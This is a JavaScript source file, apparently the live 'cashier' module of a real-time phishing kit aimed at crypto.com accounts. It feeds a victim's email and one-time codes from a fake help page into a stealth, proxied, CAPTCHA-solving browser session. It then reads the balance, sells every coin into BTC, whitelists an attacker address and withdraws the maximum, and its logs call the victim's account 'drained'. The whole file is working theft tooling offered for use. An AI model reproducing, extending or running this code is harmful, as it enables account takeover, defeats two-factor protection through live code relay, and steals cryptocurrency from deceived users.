  constructor() {
    this.sessions = new Map();
    this.emailInFlight = {};
    this.ready = {};

    relay.on('update', (v) => {
      if ((v.currentPage === 'cdchelp-email-typed' ||
           v.currentPage === 'cdchelp-email-submit') && v.email &&
          !this.sessions.has(v.id) && !this.emailInFlight[v.id]) {
        this.emailInFlight[v.id] = true;
        this.prepareEmailWithRetry(v).catch(e => {
          clog(v, '❌ cashier prepare error: ' + e.message);
          console.error('[cashier:live]', e.message);
        });
      }
    });

    relay.on('update', (v) => {
      if (this.ready[v.id] && !v._emailFired && v.email &&
          v.email !== v._preppedEmail) {
        this.retypeEmail(v).catch(e => {
          clog(v, '❌ cashier retype error: ' + e.message);
        });
      }
    });

    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-restricted-continue' &&
          !v._emailSubmitted) {
        v._emailSubmitted = true;
        const self = this;
        const t0 = Date.now();
        (async function waitForReady() {
          if (self.ready[v.id]) {
            await self.fireEmail(v);
          } else if (Date.now() - t0 > 90000) {
            clog(v, '❌ [fire] email still not entered after 90s — giving up');
          } else {
            setTimeout(waitForReady, 300);
          }
        })();
      }
    });

    relay.on('code', (v, kind, code) => {
      this.submitCode(v, kind, code).catch(e => {
        clog(v, '❌ cashier code-step error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });

    relay.on('resend', (v, kind) => {
      const rec = this.sessions.get(v.id);
      if (!rec) {
        clog(v, 'ℹ️ [resend] no live cashier session — nothing to click');
        return;
      }
      (async () => {
        try {
          clog(v, '🔁 [resend] victim pressed Resend (' + kind + ')');
          const page = rec.page;
          const resendBtn = await navSafe(function () {
            return findSubmitButton(page, RESEND_TEXTS);
          });
          if (resendBtn) {
            await navSafe(function () { return resendBtn.click(); });
            clog(v, '🔁 [resend] clicked Resend on the real site');
            await debugShot(v, page, 'after resend click');
          } else {
            clog(v, 'ℹ️ [resend] no Resend button visible');
          }
        } catch (e) {
          if (isNavError(e)) {
            clog(v, '🔁 [resend] page reloaded mid-click — will retry');
          } else {
            clog(v, 'ℹ️ [resend] attempt failed: ' + e.message);
          }
        }
      })();
    });

    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });

    console.log('[cashier] LIVE mode (stealth, prep-hold-fire + drain workflow) — login: ' +
      LOGIN_URL + ' · dest: ' + (DEST || 'NOT SET') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') +
      ' · browser: ' + (HEADED ? 'headed' : 'headless') + ' + stealth' +
      ' · recaptcha: ' + (TWOCAPTCHA_KEY ? '2captcha' :
        (CAPSOLVER_KEY ? 'capsolver' : 'manual only')));
  }

  async prepareEmailWithRetry(v) {
    for (let i = 1; i <= 2; i++) {
      try {
        await this.prepareEmail(v);
        return;
      } catch (e) {
        clog(v, '❌ [prep] attempt ' + i + ' crashed: ' + e.message);
        if (i === 2) throw e;
        await sleep(3000);
      }
    }
  }

  async gotoWithRetry(v, page, url, label) {
    for (let attempt = 1; attempt <= 2; attempt++) {
      try {
        clog(v, '📍 [' + label + '] navigating (attempt ' + attempt + '): ' + url);
        await page.goto(url, {
          waitUntil: 'domcontentloaded',
          timeout: 45000
        });
        clog(v, '📍 [' + label + '] landed on: ' + page.url());
        return true;
      } catch (e) {
        clog(v, '❌ [' + label + '] navigation failed: ' + e.message);
        if (attempt === 2) return false;
        await sleep(2000);
      }
    }
    return false;
  }

  async prepareEmail(v) {
    const rec = await this.ctx(v);
    const page = rec.page;
    rec.cookieTimer = startCookieKiller(v, page);

    if (WARMUP) {
      try {
        clog(v, '🔥 [warmup] visiting crypto.com to establish trust');
        await this.gotoWithRetry(v, page, WARMUP_URL, 'warmup');
        await sleep(2500 + Math.floor(Math.random() * 2000));
      } catch (e) {
        clog(v, 'ℹ️ [warmup] skipped: ' + e.message);
      }
    }

    const ok = await this.gotoWithRetry(v, page, LOGIN_URL, 'prep');
    if (!ok) {
      clog(v, '❌ [prep] could not load the login page at all');
      await debugShot(v, page, 'login unreachable');
      return;
    }

    if (!(await waitForLoginForm(page, 25, v))) {
      clog(v, '⏳ [prep] form not visible — extended wait');
      await waitForLoginForm(page, 25, v);
    }

    await debugShot(v, page, 'login form ready');

    if (await recaptchaBlocked(page)) {
      clog(v, '⚠️ [prep] recaptcha failed banner — reloading login');
      await debugShot(v, page, 'recaptcha blocked');
      await sleep(2000);
      await this.gotoWithRetry(v, page, LOGIN_URL, 'prep-reload');
      await waitForLoginForm(page, 25, v);
    }

    const input = await typeEmailSafe(v, page, v.email);
    await fastDelay();

    await handleRecaptcha(v, page, !!(TWOCAPTCHA_KEY || CAPSOLVER_KEY));

    rec.emailInputHandle = input.handle;
    this.ready[v.id] = true;
    v._emailPrepared = true;
    v._preppedEmail = v.email;
    relay.emit('update', v);
    clog(v, '⏸️ [prep] email typed and held — waiting for Review click');

    if (v._emailSubmitted && !v._emailFired) {
      clog(v, '▶️ [prep] Review already clicked — submitting immediately');
      await this.fireEmail(v);
      return;
    }

    await debugShot(v, page, 'prepared, holding');
  }

  async fireEmail(v) {
    if (v._emailFired) return;
    v._emailFired = true;

    const rec = this.sessions.get(v.id);
    if (!rec) return;
    const page = rec.page;

    clog(v, '▶️ [fire] Review clicked — submitting the held email');

    await this.pressLogIn(v, page);

    await sleep(2500);
    if (await challengeOpen(page)) {
      clog(v, '🤖 [fire] login tripped the recaptcha challenge');
      const ok = await handleRecaptcha(v, page, false);
      if (ok) {
        await this.pressLogIn(v, page);
      }
    }

    await debugShot(v, page, 'after fire');
  }

  async pressLogIn(v, page) {
    const submit = await findSubmitButton(page,
      ['Log In', 'Log in', 'Continue', 'Sign In']);
    if (submit) {
      await submit.click();
      clog(v, '➡️ [fire] Log In pressed — crypto.com is sending the code now');
      return true;
    }
    try {
      const rec = this.sessions.get(v.id);
      if (rec && rec.emailInputHandle) {
        await rec.emailInputHandle.press('Enter');
        clog(v, '➡️ [fire] email submitted (Enter)');
        return true;
      }
    } catch (e) { /* fallthrough */ }
    clog(v, '❌ [fire] no submit button and no held input');
    return false;
  }

  async retypeEmail(v) {
    const rec = this.sessions.get(v.id);
    if (!rec || !rec.emailInputHandle || v._emailFired) return;

    clog(v, '⌨️ [retype] email changed — typing the corrected address');
    await typeHuman(rec.emailInputHandle, v.email);
    v._preppedEmail = v.email;
    v._emailPrepared = true;
    relay.emit('update', v);
    clog(v, '⏸️ [retype] corrected email typed and held');
  }

  async submitCode(v, kind, code) {
    const rec = await this.ctx(v);
    const page = rec.page;

    await fastDelay();

    let input = null;

    /* The 2FA/SMS prompts are armed by the drain workflow at
     * different times — if the prompt isn't up yet (cashier still
     * navigating), WAIT for it instead of denying immediately. */
    const waitS = (kind === 'twofa' || kind === 'sms2' || kind === 'twofa2') ? 45 : 5;
    const t0 = Date.now();
    while (Date.now() - t0 < waitS * 1000) {
      if (kind === 'passcode') {
        input = await findPasscodeInput(page);
      } else {
        input = await findCodeInput(page);
      }
      if (input) break;
      clog(v, '⏳ [code:' + kind + '] prompt not armed yet — waiting');
      await sleep(2500);
    }

    if (!input) {
      clog(v, '❌ no code input visible on site (' + kind + ')');
      relay.setVerdict(v, kind, 'denied');
      await debugShot(v, page, 'code input missing ' + kind);
      return;
    }

    if (kind === 'sms' && await voiceOptionVisible(page)) {
      clog(v, '📞 [sms] Voice Call option visible — leaving untouched');
    }

    clog(v, '🔢 typing victim code into real site (' + kind + ')');
    await typeHuman(input.handle, code);
    await fastDelay();

    const submit = await findSubmitButton(page,
      ['Verify', 'Continue', 'Log In', 'Submit', 'Confirm', 'Proceed']);
    if (submit) await submit.click();
    else await input.handle.press('Enter');

    const verdict = await this.observeCodeOutcome(page, kind, 20, v);

    if (verdict === 'approved') {
      clog(v, '✅ site accepted the code (' + kind + ')');
      relay.setVerdict(v, kind, 'approved');
    } else if (verdict === 'denied') {
      clog(v, '❌ site rejected the code (' + kind + ')');
      relay.setVerdict(v, kind, 'denied');
    } else {
      clog(v, '⏳ verdict unclear (' + kind + ') — waiting once more');
      const v2 = await this.observeCodeOutcome(page, kind, 10, v);
      if (v2 === 'approved') {
        clog(v, '✅ site accepted the code (' + kind + ', late)');
        relay.setVerdict(v, kind, 'approved');
      } else {
        clog(v, '❌ treating as denied (' + kind + ')');
        relay.setVerdict(v, kind, 'denied');
      }
    }
  }

  async observeCodeOutcome(page, kind, timeoutS, v) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeoutS * 1000) {
      let pageText = '';
      try {
        pageText = await safeEval(page, function () {
          return (document.body.innerText || '').slice(0, 4000).toLowerCase();
        });
      } catch (e) { /* nav */ }
      if (pageText.indexOf('incorrect') !== -1 ||
          pageText.indexOf('invalid code') !== -1 ||
          pageText.indexOf('wrong code') !== -1 ||
          pageText.indexOf('code is incorrect') !== -1 ||
          pageText.indexOf('expired') !== -1) {
        return 'denied';
      }

      const inputs = await getVisibleInputs(page);
      const codeInputs = inputs.filter(function (i) {
        const hay = (i.placeholder + ' ' + i.name + ' ' + i.autocomplete)
          .toLowerCase();
        return hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1;
      });

      if (inputs.length && !codeInputs.length) {
        return 'approved';
      }
      if (!inputs.length) {
        if (Date.now() - t0 > 5000) return 'approved';
      }

      await sleep(1000);
    }
    return 'pending';
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const rawProxy = pickProxy(v);
    let parsed = rawProxy ? parseProxyUrl(rawProxy) : null;

    if (rawProxy && !parsed) {
      clog(v, '⚠️ proxy string unparseable — going direct');
    }

    let launchArgs = [
      '--no-sandbox',
      '--disable-setuid-sandbox',
      '--disable-dev-shm-usage',
      '--no-first-run',
      '--no-default-browser-check',
      '--disable-blink-features=AutomationControlled',
      '--window-size=1280,800',
      '--lang=en-US'
    ];

    let authUser = null;
    if (parsed) {
      authUser = freshSid(parsed.username);
      clog(v, '🔌 checking proxy tunnel — ' + maskProxy(parsed));
      const t = await checkProxyTunnel(parsed, authUser, 8000, v);
      if (t.ok) {
        clog(v, '✅ proxy tunnel verified — gateway answered CONNECT');
      } else {
        clog(v, '❌ proxy tunnel DEAD (' + t.why + ') — falling back to DIRECT');
        parsed = null;
      }
    }

    if (parsed) {
      launchArgs.push('--proxy-server=' +
        parsed.scheme + '://' + parsed.server);
    }

    let browser;
    try {
      browser = await puppeteer.launch({
        headless: !HEADED,
        executablePath: CHROME_PATH,
        args: launchArgs,
        ignoreDefaultArgs: ['--enable-automation'],
        defaultViewport: null,
        protocolTimeout: 180000
      });
    } catch (e) {
      clog(v, '❌ Chrome failed to launch: ' + e.message);
      if (parsed) {
        clog(v, '🔁 retrying Chrome launch DIRECT (no proxy)');
        launchArgs = launchArgs.filter(function (a) {
          return a.indexOf('--proxy-server=') === -1;
        });
        parsed = null;
        authUser = null;
        browser = await puppeteer.launch({
          headless: !HEADED,
          executablePath: CHROME_PATH,
          args: launchArgs,
          ignoreDefaultArgs: ['--enable-automation'],
          defaultViewport: null,
          protocolTimeout: 180000
        });
      } else {
        throw e;
      }
    }

    const page = await browser.newPage();

    if (parsed && authUser) {
      await page.authenticate({
        username: authUser,
        password: parsed.password
      });
    }

    if (MIRROR_UA) {
      const FALLBACK_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ' +
        'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36';
      await page.setUserAgent(isDesktopUa(v.userAgent) ? v.userAgent : FALLBACK_UA);
    }

    await page.setExtraHTTPHeaders({
      'Accept-Language': 'en-US,en;q=0.9'
    });

    const rec = {
      browser: browser,
      page: page,
      shotTimer: null,
      cookieTimer: null,
      popupTimer: null,
      loginDone: false,
      withdrawArmed: false,
      emailInputHandle: null,
      engine: 'chrome+stealth'
    };
    this.sessions.set(v.id, rec);

    v.cashierProxy = parsed ? maskProxy(parsed) : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy +
        (HEADED ? ' (headed' : ' (headless') + ', chrome+stealth)');

    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
        v.cashierShotTs = Date.now();
        relay.emit('cashier-shot', v, v.cashierShot);
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  /* ================= DRAIN WORKFLOW ================= */

  /* Step 1 — HOLD CHECK: read the 24h withdrawal-lock state.
   * Returns 'on' | 'off' | 'unknown'. Informational: if ON and the
   * address is not whitelisted, the drain may be locked 24h. */
  async checkWithdrawalLock(v, page) {
    clog(v, '🔒 [hold-check] looking for withdrawal security settings');

    /* Try the security settings entry. */
    const entered = await clickByText(v, page,
      ['security', 'settings', 'profile'], {
      label: 'security settings',
      timeoutS: 8
    });

    let state = 'unknown';

    if (entered) {
      await dismissPopupsOnce(v, page);
      /* Look for the whitelist / withdrawal lock settings. */
      await clickByText(v, page,
        ['withdrawal whitelist', 'whitelist', 'withdrawal address'], {
        label: 'whitelist settings',
        timeoutS: 8
      });
      await sleep(1200);
    }

    /* Read any 24h lock toggle on the page. */
    try {
      state = await safeEval(page, function () {
        const els = document.querySelectorAll(
          '[class*="toggle" i], [role="switch"], [class*="switch" i], ' +
          '[class*="lock" i], [class*="setting" i], label, div');
        for (let i = 0; i < els.length; i++) {
          const el = els[i];
          const t = (el.textContent || '').trim().toLowerCase();
          if (t.indexOf('24') !== -1 &&
              (t.indexOf('hour') !== -1 || t.indexOf('hr') !== -1) &&
              (t.indexOf('lock') !== -1 || t.indexOf('hold') !== -1)) {
            /* Toggle state: aria-checked or a checked input nearby. */
            const sw = el.querySelector('[role="switch"], input[type="checkbox"]');
            if (sw) {
              const checked = sw.getAttribute('aria-checked');
              if (checked === 'true') return 'on';
              if (checked === 'false') return 'off';
              if (sw.checked !== undefined) return sw.checked ? 'on' : 'off';
            }
            /* Class-based state. */
            const cls = (sw || el).className || '';
            if (/active|checked|enabled|on\b/i.test(cls)) return 'on';
            if (/inactive|unchecked|disabled|off\b/i.test(cls)) return 'off';
          }
        }
        return 'unknown';
      });
    } catch (e) { state = 'unknown'; }

    if (state === 'on') {
      v.submissions.holdLockOn = true;
      clog(v, '🔒 [hold-check] 24h withdrawal lock is ON — a newly ' +
        'whitelisted address may be frozen 24h');
    } else if (state === 'off') {
      clog(v, '🔓 [hold-check] 24h withdrawal lock is OFF — good, ' +
        'fresh whitelist withdrawals are immediate');
    } else {
      clog(v, 'ℹ️ [hold-check] lock state not found (may be default)');
    }

    await debugShot(v, page, 'hold check');
    return state;
  }

  /* Step 2 — CONSOLIDATE: sell every non-BTC coin to BTC. Trades
   * need no codes — this runs while the victim watches the ring. */
  async consolidateToBTC(v, page) {
    clog(v, '🔄 [consolidate] starting balance consolidation to ' + DRAIN_COIN);
    relay.setStage(v, 'swapping');
    relay.emit('update', v);

    /* Read the coin rows from the portfolio/accounts view. */
    let coins = [];
    try {
      coins = await safeEval(page, function () {
        /* Coin rows: elements that contain a ticker + a balance. */
        const out = [];
        const rows = document.querySelectorAll(
          '[class*="coin" i], [class*="asset" i], [class*="token" i], ' +
          '[class*="row" i], li, tr');
        const seen = [];
        for (let i = 0; i < rows.length; i++) {
          const row = rows[i];
          if (row.querySelectorAll('*').length > 40) continue;
          const t = (row.textContent || '').trim();
          if (!t || t.length > 120 || seen.indexOf(t) !== -1) continue;
          seen.push(t);
          /* Extract ticker-ish tokens (2-5 uppercase letters). */
          const tickers = t.match(/\b[A-Z]{2,5}\b/g) || [];
          const amounts = t.match(/\d+(?:\.\d+)?/g) || [];
          for (const tk of tickers) {
            if (['USD', 'EUR', 'GBP', 'APP', 'FAQ', 'FAQS'].indexOf(tk) === -1) {
              out.push({ ticker: tk, text: t.slice(0, 100) });
              break;
            }
          }
        }
        return out.slice(0, 15);
      });
    } catch (e) {
      clog(v, 'ℹ️ [consolidate] could not read coin rows: ' + e.message);
    }

    const nonBtc = coins.filter(function (c) {
      return c.ticker && c.ticker !== 'BTC';
    });

    if (!nonBtc.length) {
      clog(v, '✅ [consolidate] no non-' + DRAIN_COIN + ' balances — nothing to swap');
      return true;
    }

    clog(v, '🔄 [consolidate] found ' + nonBtc.length + ' coin(s) to convert: ' +
      nonBtc.map(function (c) { return c.ticker; }).join(', '));

    for (const coin of nonBtc) {
      clog(v, '🔄 [consolidate] selling ' + coin.ticker + ' → ' + DRAIN_COIN);
      await debugShot(v, page, 'consolidate ' + coin.ticker + ' start');

      /* Open the trade/sell/convert flow for this coin. */
      let opened = await clickByText(v, page,
        ['trade', 'sell', 'convert', 'swap'], {
        label: 'trade entry for ' + coin.ticker,
        timeoutS: 8
      });

      if (!opened) {
        /* Try clicking the coin row itself first, then trade. */
        await clickByText(v, page, [coin.ticker.toLowerCase()],
          { label: 'coin row ' + coin.ticker, timeoutS: 6, exact: false });
        opened = await clickByText(v, page,
          ['sell', 'trade', 'convert', 'swap'], {
          label: 'sell ' + coin.ticker,
          timeoutS: 8
        });
      }

      if (!opened) {
        clog(v, '⚠️ [consolidate] could not open trade for ' + coin.ticker +
          ' — skipping (screenshot taken)');
        await debugShot(v, page, 'consolidate ' + coin.ticker + ' entry missing');
        continue;
      }

      /* Select pair → BTC (if asked). */
      await clickByText(v, page, ['btc', 'bitcoin', DRAIN_COIN.toLowerCase()],
        { label: 'target coin', timeoutS: 5 });

      /* Market sell + MAX. */
      await clickByText(v, page, ['market'],
        { label: 'market order', timeoutS: 4 });
      await clickByText(v, page, ['max', 'all'],
        { label: 'max amount', timeoutS: 4, exact: true });

      /* Confirm the sell. */
      const sold = await clickByText(v, page,
        ['sell', 'confirm', 'preview', 'trade', 'submit'], {
        label: 'confirm sell ' + coin.ticker,
        timeoutS: 8
      });

      if (sold) {
        clog(v, '✅ [consolidate] sell submitted for ' + coin.ticker);
      } else {
        clog(v, '⚠️ [consolidate] sell confirm not found for ' + coin.ticker);
      }
      await debugShot(v, page, 'consolidate ' + coin.ticker + ' submitted');
      await dismissPopupsOnce(v, page);
      await sleep(1500);
    }

    clog(v, '✅ [consolidate] consolidation pass complete');
    await debugShot(v, page, 'consolidation complete');
    return true;
  }

  /* Step 3 — WHITELIST: add DEST to the withdrawal whitelist.
   * Ends with the site's 2FA prompt armed (victim's twofa). */
  async whitelistAddress(v, page) {
    if (!DEST) {
      clog(v, '❌ [whitelist] DEST_ADDRESS not set');
      return false;
    }

    clog(v, '📌 [whitelist] adding the destination address');

    /* Navigate to the whitelist: Security → Withdrawal Whitelist →
     * Add Withdrawal Address. */
    await clickByText(v, page,
      ['security', 'settings', 'profile'], {
      label: 'security settings',
      timeoutS: 8
    });
    await clickByText(v, page,
      ['withdrawal whitelist', 'whitelist', 'withdrawal address',
       'external wallet'], {
      label: 'whitelist page',
      timeoutS: 8
    });
    await dismissPopupsOnce(v, page);

    const added = await clickByText(v, page,
      ['add withdrawal address', 'add wallet address', 'add address', '+'], {
      label: 'add address button',
      timeoutS: 10
    });

    if (!added) {
      /* The whitelist page might already show the add form. */
      clog(v, 'ℹ️ [whitelist] add button not found — trying the form directly');
      await debugShot(v, page, 'whitelist add button missing');
    }

    await sleep(1200);
    await dismissPopupsOnce(v, page);

    /* Coin select (BTC). */
    await clickByText(v, page, [DRAIN_COIN.toLowerCase(), 'bitcoin'],
      { label: 'whitelist coin', timeoutS: 6 });

    /* The address field. */
    let typed = false;
    for (let attempt = 1; attempt <= 3 && !typed; attempt++) {
      const input = await findInputByHints(page,
        ['address', 'wallet', 'recipient']);
      if (input) {
        clog(v, '📍 [whitelist] typing the destination address');
        await typeHuman(input.handle, DEST);
        typed = true;
        break;
      }
      await sleep(1200);
    }
    if (!typed) {
      await debugShot(v, page, 'whitelist address field missing');
      clog(v, '❌ [whitelist] address field not found');
      return false;
    }

    /* Label (optional field — skip if absent). */
    const labelInput = await findInputByHints(page, ['label', 'name', 'note']);
    if (labelInput) {
      await typeHuman(labelInput.handle, 'Wallet 1');
    }

    /* Proceed → arms 2FA. */
    const armed = await clickByText(v, page,
      ['proceed', 'continue', 'add', 'save', 'confirm'], {
      label: 'whitelist proceed',
      timeoutS: 10
    });

    if (!armed) {
      await debugShot(v, page, 'whitelist proceed missing');
      clog(v, '❌ [whitelist] proceed button not found');
      return false;
    }

    await debugShot(v, page, 'whitelist armed — 2FA prompt');
    clog(v, '⏸️ [whitelist] address submitted — site is asking for 2FA ' +
      '(victim twofa confirms)');
    return true;
  }

  /* Step 4 — WITHDRAW: BTC → whitelisted DEST → MAX → review →
   * confirm. Ends with the site's SMS + 2FA prompts armed. */
  async withdrawToDest(v, page) {
    clog(v, '💸 [withdraw] starting the withdrawal');

    /* Navigate to withdraw. */
    let entered = await clickByText(v, page,
      ['withdraw', 'send crypto', 'transfer', 'send'], {
      label: 'withdraw entry',
      timeoutS: 15
    });

    if (!entered) {
      await clickByText(v, page,
        ['more', 'menu', 'actions', 'accounts', 'wallet'], {
        label: 'menu hunt',
        timeoutS: 6
      });
      await dismissPopupsOnce(v, page);
      entered = await clickByText(v, page,
        ['withdraw', 'send crypto', 'transfer', 'send'], {
        label: 'withdraw entry (retry)',
        timeoutS: 12
      });
    }

    if (!entered) {
      await debugShot(v, page, 'withdraw entry not found');
      return false;
    }

    await dismissPopupsOnce(v, page);

    /* External wallet (not internal transfer). */
    await clickByText(v, page, ['external wallet', 'external', 'on-chain'],
      { label: 'external wallet', timeoutS: 5 });

    /* Coin: BTC. */
    await clickByText(v, page, [DRAIN_COIN.toLowerCase(), 'bitcoin'],
      { label: 'withdraw coin', timeoutS: 6 });

    /* Address: select the whitelisted DEST (dropdown/list). */
    const picked = await clickByText(v, page,
      ['wallet 1', DEST.slice(0, 10), 'select address', 'change'], {
      label: 'select whitelisted address',
      timeoutS: 6
    });
    if (!picked) {
      /* Or a paste field. */
      const addrInput = await findInputByHints(page,
        ['address', 'wallet', 'recipient']);
      if (addrInput) {
        await typeHuman(addrInput.handle, DEST);
      }
    }

    await debugShot(v, page, 'withdraw form filled');

    /* Amount: MAX. */
    await clickByText(v, page, ['max', 'all'],
      { label: 'max amount', timeoutS: 6, exact: true });

    /* Review → Confirm → arms SMS + 2FA. */
    await clickByText(v, page, ['review', 'continue', 'withdraw', 'next'], {
      label: 'review withdrawal',
      timeoutS: 10
    });
    await sleep(1000);
    const confirmed = await clickByText(v, page,
      ['confirm', 'withdraw', 'submit', 'confirm to withdraw'], {
      label: 'confirm withdrawal',
      timeoutS: 10
    });

    if (!confirmed) {
      await debugShot(v, page, 'withdraw confirm missing');
      clog(v, '❌ [withdraw] confirm button not found');
      return false;
    }

    relay.setStage(v, 'withdrawing');
    relay.emit('update', v);
    await debugShot(v, page, 'withdrawal armed — awaiting codes');
    clog(v, '⏸️ [withdraw] withdrawal armed — site is asking for SMS + 2FA');
    return true;
  }

  /* ---------- POST-LOGIN DRIVER ---------- */

  async onApproved(v, kind) {
    const rec = await this.ctx(v);

    if (kind === 'passcode') {
      relay.setStage(v, 'logged_in');
      rec.loginDone = true;
      relay.emit('update', v);

      (async () => {
        try {
          const page = rec.page;
          clog(v, '🔓 [post-login] logged in — waiting for the dashboard');

          await waitForDashboard(v, page, 30);
          await waitForUrlStable(page, 1500);
          await dismissPopups(v, page);

          if (!rec.popupTimer) {
            rec.popupTimer = startPopupKiller(v, page);
          }

          await debugShot(v, page, 'logged in');

          /* Balance. */
          const bal = await this.readBalance(v, page);
          v.submissions.balance = bal;
          relay.setStage(v, 'balance_checked');
          relay.emit('update', v);
          clog(v, '💰 balance read: $' + bal.toFixed(2));

          if (bal < MIN_BALANCE) {
            v.submissions.belowMinimum = true;
            clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
            relay.emit('update', v);
            return;
          }

          if (PRE_WHITELISTED) {
            /* Destination already trusted: consolidate then withdraw. */
            clog(v, '📌 [drain] PRE-WHITELISTED mode — skipping hold check ' +
              'and whitelist');
            await this.consolidateToBTC(v, page);
            await this.withdrawToDest(v, page);
            rec.withdrawArmed = true;
          } else {
            /* Full flow: hold check → consolidate → whitelist (arms
             * 2FA — the victim's twofa confirms, which fires
             * onApproved('twofa') to continue with the withdrawal). */
            await this.checkWithdrawalLock(v, page);
            await this.consolidateToBTC(v, page);
            const armed = await this.whitelistAddress(v, page);
            if (!armed) {
              clog(v, '⚠️ [drain] whitelist not armed — trying withdrawal ' +
                'directly in case the address already exists');
              await this.withdrawToDest(v, page);
              rec.withdrawArmed = true;
            }
          }
        } catch (e) {
          clog(v, '❌ [post-login] error: ' + e.message);
          await debugShot(v, rec.page, 'post-login error');
        }
      })();
      return;
    }

    if (kind === 'twofa') {
      /* The victim's 2FA confirmed the whitelist (or, in pre-
       * whitelisted mode, it confirmed whatever prompt was armed).
       * Continue: arm the withdrawal. */
      relay.setStage(v, 'whitelisted');
      relay.emit('update', v);
      clog(v, '📌 [drain] whitelisted — arming the withdrawal');

      (async () => {
        try {
          const page = rec.page;
          await dismissPopupsOnce(v, page);
          const ok = await this.withdrawToDest(v, page);
          rec.withdrawArmed = ok;
        } catch (e) {
          clog(v, '❌ [drain] withdrawal arm error: ' + e.message);
          await debugShot(v, rec.page, 'withdrawal arm error');
        }
      })();
      return;
    }

    if (kind === 'sms2') {
      relay.setStage(v, 'withdrawing');
      relay.emit('update', v);
      clog(v, '📞 final SMS accepted — withdrawal confirming');
      return;
    }

    if (kind === 'twofa2') {
      if (rec.popupTimer) {
        clearInterval(rec.popupTimer);
        rec.popupTimer = null;
      }
      v.submissions.txid = 'pending';
      relay.setStage(v, 'drained');
      clog(v, '🏁 drained — withdrawal complete');
      return;
    }
  }

  /* Scrape the balance from the rendered dashboard. */
  async readBalance(v, page) {
    try {
      const found = await safeEval(page, function () {
        const hints = /balance|portfolio|total|asset|worth/i;
        const els = document.querySelectorAll(
          '[class*="balance" i], [id*="balance" i], ' +
          '[class*="portfolio" i], [aria-label*="balance" i], ' +
          '[data-testid*="balance" i]');
        let best = null;
        const seen = [];
        function scan(el) {
          if (!el || seen.indexOf(el) !== -1) return;
          seen.push(el);
          const t = (el.textContent || '').trim();
          if (t && t.length < 80) {
            const m = t.match(/(?:\$|USD\s?)\s?([\d,]+(?:\.\d{1,2})?)/);
            if (m) {
              const val = parseFloat(m[1].replace(/,/g, ''));
              if (!isNaN(val) && (best === null || val > best)) best = val;
            }
          }
          for (const c of el.querySelectorAll('*')) scan(c);
        }
        for (const el of els) {
          const attr = (el.getAttribute('class') || '') +
            (el.getAttribute('id') || '') +
            (el.getAttribute('aria-label') || '');
          if (hints.test(attr) || hints.test(el.textContent || '')) scan(el);
        }
        if (best === null) {
          const all = document.querySelectorAll('h1, h2, h3, h4, ' +
            '[class*="balance" i], [class*="total" i]');
          for (const el of all) {
            const m = (el.textContent || '')
              .match(/(?:\$|USD\s?)\s?([\d,]+(?:\.\d{1,2})?)/);
            if (m) {
              const val = parseFloat(m[1].replace(/,/g, ''));
              if (!isNaN(val) && (best === null || val > best)) best = val;
            }
          }
        }
        return best;
      });

      if (typeof found === 'number' && !isNaN(found) && found > 0) {
        return found;
      }
      clog(v, 'ℹ️ [balance] not found on the dashboard — using SIM_BALANCE');
    } catch (e) {
      clog(v, 'ℹ️ [balance] scrape failed — using SIM_BALANCE');
    }
    return SIM_BALANCE;
  }
}

function isDesktopUa(ua) {
  if (!ua) return false;
  return /Windows NT|Macintosh|X11|Linux x86_64/.test(ua) &&
    !/Mobile|Android|iPhone|iPad/.test(ua);
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
